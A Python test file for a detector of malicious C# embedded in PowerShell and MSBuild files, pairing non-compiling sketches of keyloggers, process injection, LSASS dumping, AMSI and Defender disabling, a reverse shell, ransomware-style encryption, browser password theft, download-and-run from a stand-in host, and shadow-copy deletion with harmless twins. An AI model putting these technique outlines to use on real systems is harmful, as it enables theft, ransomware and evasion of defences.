# SPDX-License-Identifier: GPL-3.0-or-later
# Copyright (C) 2026 Riza Karlsen
"""C# code that a PowerShell script compiles while it runs. The samples are sketches in which only the telling names stand: they lack
their declarations and values, would not compile, and are rated as text in memory. '~~' splits the telling words. Every one has an
ordinary twin that uses the same part of Windows for what administrators and tools use it for."""
import base64
import os
import sys
import time
import unittest

sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
from tests import _env                                                  # noqa: F401  (sets the data folder)
import coderules as C
from tests.test_file_techniques import rate, why
from tests.test_running_code import plain

DLL = '[DllImport("%s.dll", SetLastError = true)] static extern %s;\n'


def dll(lib, *names):
    return ''.join(DLL % (lib, 'IntPtr ' + x + '(IntPtr a)') for x in names)


# name: (does harm, ordinary twin)
CODE = {
    'keyboard hook to a file': (
        dll('user32', 'SetWindows~~HookEx', 'CallNextHookEx') + 'const int WH = 13;\nstatic void Go() { h = SetWindows~~HookEx(WH, proc, m, 0); }\n'
        'static IntPtr Proc(int n, IntPtr w, IntPtr l) { int vk = Marshal.ReadInt32(l); File.AppendAll~~Text(log, ((Keys)vk).ToString()); return CallNextHookEx(h, n, w, l); }',
        dll('user32', 'SetWindows~~HookEx', 'CallNextHookEx') + 'const int WH = 13;\nstatic void Go() { h = SetWindows~~HookEx(WH, proc, m, 0); }\n'
        'static IntPtr Proc(int n, IntPtr w, IntPtr l) { int vk = Marshal.ReadInt32(l); if (vk == 0x5B) return (IntPtr)1; return CallNextHookEx(h, n, w, l); }'),
    'asks for every key': (
        dll('user32', 'GetAsyncKey~~State') + 'static void Go() { while (true) { Thread.Sleep(10); for (int i = 8; i < 255; i++) { if (GetAsyncKey~~State(i) == -32767) sw.Write((Keys)i); } } }',
        dll('user32', 'GetAsyncKey~~State') + 'static bool Down() { return GetAsyncKey~~State(0x10) != 0; }'),
    'keyboard hook by mail': (
        dll('user32', 'SetWindows~~HookEx') + 'static void Go() { h = SetWindows~~HookEx(13, proc, m, 0); }\nstatic void Tick() { var c = new SmtpClient(host); c.Send(new MailMessage(a, b, "keys", buf)); }',
        'static void Go() { var c = new SmtpClient(host); c.Send(new MailMessage(a, b, "backup", "finished")); }'),
    'code into another program': (
        dll('kernel32', 'OpenProcess', 'VirtualAll~~ocEx', 'WriteProcess~~Memory', 'CreateRemote~~Thread') +
        'static void Go(int id) { var p = OpenProcess(0x1F0FFF, false, id); var a = VirtualAll~~ocEx(p, z, n, 0x3000, 0x40); WriteProcess~~Memory(p, a, buf, n, out w); CreateRemote~~Thread(p, z, 0, a, z, 0, z); }',
        dll('kernel32', 'OpenProcess', 'QueryFullProcessImageName', 'CloseHandle') + 'static string Path(int id) { var p = OpenProcess(0x1000, false, id); QueryFullProcessImageName(p, 0, sb, ref n); CloseHandle(p); return sb.ToString(); }'),
    'machine code by thread': (
        dll('kernel32', 'VirtualAll~~oc', 'CreateThr~~ead', 'WaitForSingleObject') +
        'static void Go() { byte[] buf = x; var a = VirtualAll~~oc(z, n, 0x3000, 0x40); Marshal.Co~~py(buf, 0, a, buf.Length); var t = CreateThr~~ead(z, 0, a, z, 0, z); WaitForSingleObject(t, 0xFFFFFFFF); }',
        dll('kernel32', 'GetDiskFreeSpaceEx') + 'static void Go() { var a = Marshal.AllocHGlobal(n); Marshal.Co~~py(buf, 0, a, buf.Length); Marshal.FreeHGlobal(a); }'),
    'machine code by delegate': (
        dll('kernel32', 'VirtualPro~~tect') + 'delegate void Run();\nstatic void Go() { fixed (byte* p = buf) { VirtualPro~~tect((IntPtr)p, n, 0x40, out old); ((Run)Marshal.GetDelegateForFunction~~Pointer((IntPtr)p, typeof(Run)))(); } }',
        'delegate int Add(int a, int b);\nstatic int Go() { var h = NativeLibrary.Load(path); return ((Add)Marshal.GetDelegateForFunction~~Pointer(NativeLibrary.GetExport(h, "add"), typeof(Add)))(1, 2); }'),
    'machine code by native calls': (
        dll('ntdll', 'NtAllocateVirtual~~Memory', 'NtWriteVirtual~~Memory', 'NtCreateThr~~eadEx') + 'static void Go() { NtAllocateVirtual~~Memory(p); NtWriteVirtual~~Memory(p); NtCreateThr~~eadEx(p); }',
        dll('ntdll', 'NtQueryInformationProcess') + 'static int Parent(IntPtr p) { NtQueryInformationProcess(p, 0, ref i, n, out l); return i.Parent.ToInt32(); }'),
    'another program emptied and filled': (
        dll('kernel32', 'CreateProcess', 'WriteProcess~~Memory', 'SetThread~~Context', 'Resume~~Thread') + dll('ntdll', 'NtUnmapView~~OfSection') +
        'static void Go() { CreateProcess(null, "notepad.exe", z, z, false, 0x4, z, null, ref si, out pi); NtUnmapView~~OfSection(pi.h, b); WriteProcess~~Memory(pi.h, b, buf, n, out w); SetThread~~Context(pi.t, ref c); Resume~~Thread(pi.t); }',
        dll('kernel32', 'CreateProcess') + 'static void Go() { CreateProcess(null, "notepad.exe", z, z, false, 0, z, null, ref si, out pi); }'),
    'memory of the sign-in process': (
        dll('dbghelp', 'MiniDumpWrite~~Dump') + 'static void Go() { var p = Process.GetProcessesByName("lsa~~ss")[0]; using (var f = File.Create(path)) MiniDumpWrite~~Dump(p.Handle, p.Id, f.SafeFileHandle, 2, z, z, z); }',
        dll('dbghelp', 'MiniDumpWrite~~Dump') + 'static void Crashed() { var p = Process.GetCurrentProcess(); using (var f = File.Create(path)) MiniDumpWrite~~Dump(p.Handle, p.Id, f.SafeFileHandle, 2, z, z, z); }'),
    'script check switched off': (
        dll('kernel32', 'GetProcAddress', 'LoadLibrary', 'VirtualPro~~tect') + 'static void Go() { var a = GetProcAddress(LoadLibrary("am~~si.dll"), "AmsiScan~~Buffer"); VirtualPro~~tect(a, n, 0x40, out o); Marshal.Co~~py(patch, 0, a, n); }',
        dll('kernel32', 'GetProcAddress', 'LoadLibrary') + 'static bool Has() { return GetProcAddress(LoadLibrary("user32.dll"), "SetProcessDPIAware") != z; }'),
    'record of Windows switched off': (
        dll('kernel32', 'GetProcAddress', 'VirtualPro~~tect') + 'static void Go() { var a = GetProcAddress(GetModuleHandle("ntdll.dll"), "EtwEvent~~Write"); VirtualPro~~tect(a, n, 0x40, out o); Marshal.Co~~py(patch, 0, a, n); }',
        dll('advapi32', 'EventRegister') + 'static void Go() { var s = new EventSource("Demo"); s.Write("started"); }'),
    'remote shell': (
        'static void Go() { using (var c = new Tcp~~Client(host, 4444)) { var s = c.GetStream(); var p = new Process(); p.StartInfo.FileName = "cm~~d.exe"; p.StartInfo.RedirectStandard~~Input = true; '
        'p.StartInfo.RedirectStandardOutput = true; p.Start(); p.StandardInput.WriteLine(rd.ReadLine()); } }',
        'static bool Open(string host, int port) { using (var c = new Tcp~~Client()) { return c.ConnectAsync(host, port).Wait(1000); } }'),
    'encrypts and deletes': (
        'static void Go() { foreach (var f in Directory.Get~~Files(root, "*.*", SearchOption.AllDirectories)) { var e = aes.CreateEncr~~yptor(); using (var o = new CryptoStream(File.Create(f + ".loc~~ked"), e, CryptoStreamMode.Write)) o.Write(b, 0, b.Length); File.Del~~ete(f); } }',
        'static void Go(string f) { var e = aes.CreateEncr~~yptor(); using (var o = new CryptoStream(File.Create(f + ".aes"), e, CryptoStreamMode.Write)) o.Write(b, 0, b.Length); }'),
    'passwords of the browser': (
        'static void Go() { File.Copy(local + @"\\Google\\Chrome\\User Data\\Default\\Login~~ Data", tmp); var key = Protected~~Data.Unprotect(Convert.FromBase64String(k), null, DataProtectionScope.CurrentUser); }',
        'static string Go() { return Encoding.UTF8.GetString(Protected~~Data.Unprotect(File.ReadAllBytes("settings.bin"), null, DataProtectionScope.CurrentUser)); }'),
    'fetches a program and starts it': (
        'static void Go() { new WebClient().Download~~File("http://h.invalid/a.exe", tmp + "\\\\a.exe"); Process.Start(tmp + "\\\\a.exe"); }',
        'static void Go() { new WebClient().Download~~File("https://h.invalid/table.csv", "table.csv"); }'),
    'fetches a program into memory': (
        'static void Go() { var b = new WebClient().Download~~Data("http://h.invalid/a"); Assembly.Lo~~ad(b).EntryPoint.Invoke(null, new object[] { null }); }',
        'static void Go() { Assembly.LoadFrom("tools.dll").GetType("Tools.Main").GetMethod("Run").Invoke(null, null); }'),
    'swaps wallet addresses': (
        'static void Go() { while (true) { Thread.Sleep(200); var t = Clipboard.GetText(); if (Regex.IsMatch(t, @"\\b(bc1|[13])[a-zA-HJ-NP-Z0-9]{25,39}\\b")) Clipboard.SetText(mine); } }',
        'static void Go() { var t = Clipboard.GetText(); Clipboard.SetText(t.Trim()); }'),
    'pictures of the screen': (
        'static void Go() { while (true) { g.CopyFrom~~Screen(0, 0, 0, 0, b.Size); b.Save(f); new WebClient().Upload~~File(url, f); Thread.Sleep(5000); } }',
        'static void Go() { g.CopyFrom~~Screen(0, 0, 0, 0, b.Size); b.Save("screen.png"); }'),
    'overwrites the start of the disk': (
        dll('kernel32', 'CreateFile', 'WriteFile') + 'static void Go() { var h = CreateFile(@"\\\\.\\Physical~~Drive0", 0x10000000, 3, z, 3, 0, z); WriteFile(h, new byte[512], 512, out n, z); }',
        dll('kernel32', 'CreateFile', 'DeviceIoControl') + 'static void Go() { var h = CreateFile(@"\\\\.\\Physical~~Drive0", 0, 3, z, 3, 0, z); DeviceIoControl(h, 0x2D1400, q, n, o, m, out r, z); }'),
    'makes Windows crash': (
        dll('ntdll', 'RtlAdjustPrivilege', 'NtRaiseHard~~Error') + 'static void Go() { RtlAdjustPrivilege(19, true, false, out b); NtRaiseHard~~Error(0xc0000022, 0, 0, z, 6, out r); }',
        dll('user32', 'LockWorkStation') + 'static void Go() { LockWorkStation(); }'),
    'ends the antivirus': (
        'static void Go() { foreach (var n in new[] { "MsMp~~Eng", "avp", "ek~~rn" }) foreach (var p in Process.GetProcessesByName(n)) p.Ki~~ll(); }',
        'static void Go() { foreach (var p in Process.GetProcessesByName("notepad")) p.Ki~~ll(); }'),
    'switches off Defender': (
        'static void Go() { Registry.SetValue(@"HKEY_LOCAL_MACHINE\\SOFTWARE\\Policies\\Microsoft\\Windows Def~~ender", "DisableAnti~~Spyware", 1); }',
        'static void Go() { Registry.SetValue(@"HKEY_CURRENT_USER\\Software\\Demo", "Theme", 1); }'),
    'deletes the backups': (
        'static void Go() { Process.Start("vss~~admin.exe", "delete sha~~dows /all /quiet"); }',
        'static void Go() { Process.Start("vss~~admin.exe", "list shadows"); }'),
    'becomes the system by its token': (
        dll('advapi32', 'OpenProcessToken', 'DuplicateToken~~Ex', 'CreateProcessWithToken~~W') +
        'static void Go() { var p = Process.GetProcessesByName("winlo~~gon")[0]; OpenProcessToken(p.Handle, 2, out t); DuplicateToken~~Ex(t, 0x2000000, z, 2, 1, out d); CreateProcessWithToken~~W(d, 0, null, cmd, 0, z, null, ref si, out pi); }',
        dll('advapi32', 'OpenProcessToken', 'AdjustTokenPrivileges', 'LookupPrivilegeValue') + 'static void Go() { OpenProcessToken(me, 0x28, out t); LookupPrivilegeValue(null, "SeShutdownPrivilege", ref l); AdjustTokenPrivileges(t, false, ref tp, 0, z, z); }'),
}
USING = 'using System;\nusing System.IO;\nusing System.Diagnostics;\nusing System.Runtime.InteropServices;\n'


def source(body):
    return USING + 'public class Demo {\n' + plain(body) + '\n}'


WRAPS = {
    'type definition': lambda s: 'Add-Type -TypeDefinition @"\n' + s + '\n"@\n[Demo]::Go()',
    'variable': lambda s: "$code = @'\n" + s + "\n'@\nAdd-Type $code -Language CSharp\n[Demo]::Go()",
    'compiler': lambda s: "$code = @'\n" + s + "\n'@\n$p = New-Object Microsoft.CSharp.CSharpCodeProvider\n$p.CompileAssemblyFromSource($o, $code)",
    'base64': lambda s: "$c = [Text.Encoding]::UTF8.GetString([Convert]::FromBase64String('" + base64.b64encode(s.encode()).decode() + "'))\nAdd-Type -TypeDefinition $c\n[Demo]::Go()",
}


def told(r):
    """Reasons that say what the code does, not how it is written."""
    return [(p, w) for p, w, _ in r['reasons'] if p >= 20 and not w.startswith(('hides what it does', 'heavily'))]


class InPowerShell(unittest.TestCase):
    def test_code_that_does_harm(self):
        for name, (bad, _) in CODE.items():
            for wrap, f in WRAPS.items():
                with self.subTest(name, wrap=wrap):
                    r = rate('a.ps1', f(source(bad)))
                    self.assertTrue(told(r), why(r))
                    self.assertNotEqual(r['level'], 'low', why(r))

    def test_ordinary_code(self):
        for name, (_, good) in CODE.items():
            for wrap, f in WRAPS.items():
                with self.subTest(name, wrap=wrap):
                    r = rate('a.ps1', f(source(good)))
                    self.assertEqual(r['level'], 'low', why(r))

    def test_names_put_together(self):
        for name, body in {
            'pieces': 'static void Go() { Process.Start("vss" + "admin", "delete " + "sha" + "dows /all /quiet"); }',
            'properties': 'static void Go() { var i = new ProcessStartInfo(); i.FileName = "vss~~admin.exe"; i.CreateNoWindow = true; i.Arguments = "delete sha~~dows /all"; Process.Start(i); }',
            'start info': 'static void Go() { Process.Start(new ProcessStartInfo("vss~~admin.exe", "delete sha~~dows /all") { CreateNoWindow = true }); }',
        }.items():
            with self.subTest(name):
                r = rate('a.ps1', WRAPS['variable'](source(body)))
                self.assertTrue(told(r), why(r))

    def test_everyday_code(self):
        """What scripts on the web use C# for."""
        for name, body in {
            'window to the front': dll('user32', 'SetForegroundWindow', 'ShowWindow', 'FindWindow', 'GetWindowRect') + 'static void Go() { SetForegroundWindow(FindWindow(null, t)); }',
            'wallpaper': dll('user32', 'SystemParametersInfo') + 'static void Go() { SystemParametersInfo(20, 0, path, 3); }',
            'stay awake': dll('kernel32', 'SetThreadExecutionState') + 'static void Go() { SetThreadExecutionState(0x80000003); }',
            'mouse and keys': dll('user32', 'mouse_event', 'keybd_event', 'SendInput') + 'static void Go() { keybd_event(0x5B, 0, 0, z); }',
            'key to stop': dll('user32', 'GetAsyncKey~~State') + 'static bool Stop() { return GetAsyncKey~~State(VK_ESCAPE) < 0 || GetAsyncKey~~State((int)Keys.F12) < 0; }',
            'tool with output': 'static string Go() { var i = new ProcessStartInfo("git", "status --short") { RedirectStandardOutput = true }; return Process.Start(i).StandardOutput.ReadToEnd(); }',
            'opens a page': 'static void Go() { Process.Start("https://h.invalid/help"); }',
            'reads a disk': dll('kernel32', 'CreateFile', 'ReadFile') + 'static void Go() { var h = CreateFile(@"\\\\.\\Physical~~Drive0", 0x80000000, 3, z, 3, 0, z); ReadFile(h, buf, 512, out n, z); File.WriteAllBytes("first.bin", buf); }',
            'user at the screen': dll('wtsapi32', 'WTSQueryUserToken') + dll('advapi32', 'DuplicateToken~~Ex', 'CreateProcessAs~~User') + 'static void Go() { WTSQueryUserToken(id, out t); DuplicateToken~~Ex(t, d); CreateProcessAs~~User(d, app); }',
            'unpacks settings': 'static void Go() { var s = new GZipStream(File.OpenRead("a.gz"), CompressionMode.Decompress); }',
        }.items():
            for wrap in ('type definition', 'variable'):
                with self.subTest(name, wrap=wrap):
                    r = rate('a.ps1', WRAPS[wrap](source(body)))
                    self.assertEqual(r['level'], 'low', why(r))


class Elsewhere(unittest.TestCase):
    def test_on_a_command_line(self):
        for name, (bad, good) in CODE.items():
            with self.subTest(name):
                code = "Add-Type -TypeDefinition '" + source(bad).replace('\n', ' ') + "'"
                self.assertTrue(C.signs(code) or name in ('fetches a program and starts it', 'switches off Defender'), code[:80])
                self.assertEqual(list(C.signs("Add-Type -TypeDefinition '" + source(good).replace('\n', ' ') + "'")), [])

    def test_in_a_build_file(self):
        def build(body):
            return ('<Project><UsingTask TaskName="A" TaskFactory="CodeTaskFactory"><Task><Code Type="Class" Language="cs"><![CDATA[' + source(body) +
                    ']]></Code></Task></UsingTask></Project>')
        for name in ('machine code by native calls', 'remote shell', 'passwords of the browser', 'makes Windows crash'):
            with self.subTest(name):
                r = rate('a.csproj', build(CODE[name][0]))
                self.assertTrue(told(r), why(r))
                self.assertEqual(rate('a.csproj', build(CODE[name][1]))['level'], 'low')


class Limits(unittest.TestCase):
    def test_no_script_can_hold_it_up(self):
        for piece in ('process.start(', 'process.start("a", ', 'filename = "a"; ', 'arguments = "a" ', 'filename = "a"; arguments = "b"; ', 'new processstartinfo(', '"a" + ', '@"', 'virtualalloc ',
                      'getasynckeystate(a', 'clipboard.gettext( [13][ ', '.downloadfile( .exe ', 'frombase64string( ', 'assembly.load( ', 'enuma('):
            with self.subTest(piece):
                text = 'add-type using system ' + piece * (C.WINDOW // len(piece))
                t = time.perf_counter()
                C.csharp_signs(text)
                self.assertLess(time.perf_counter() - t, 2)


if __name__ == '__main__':
    unittest.main()
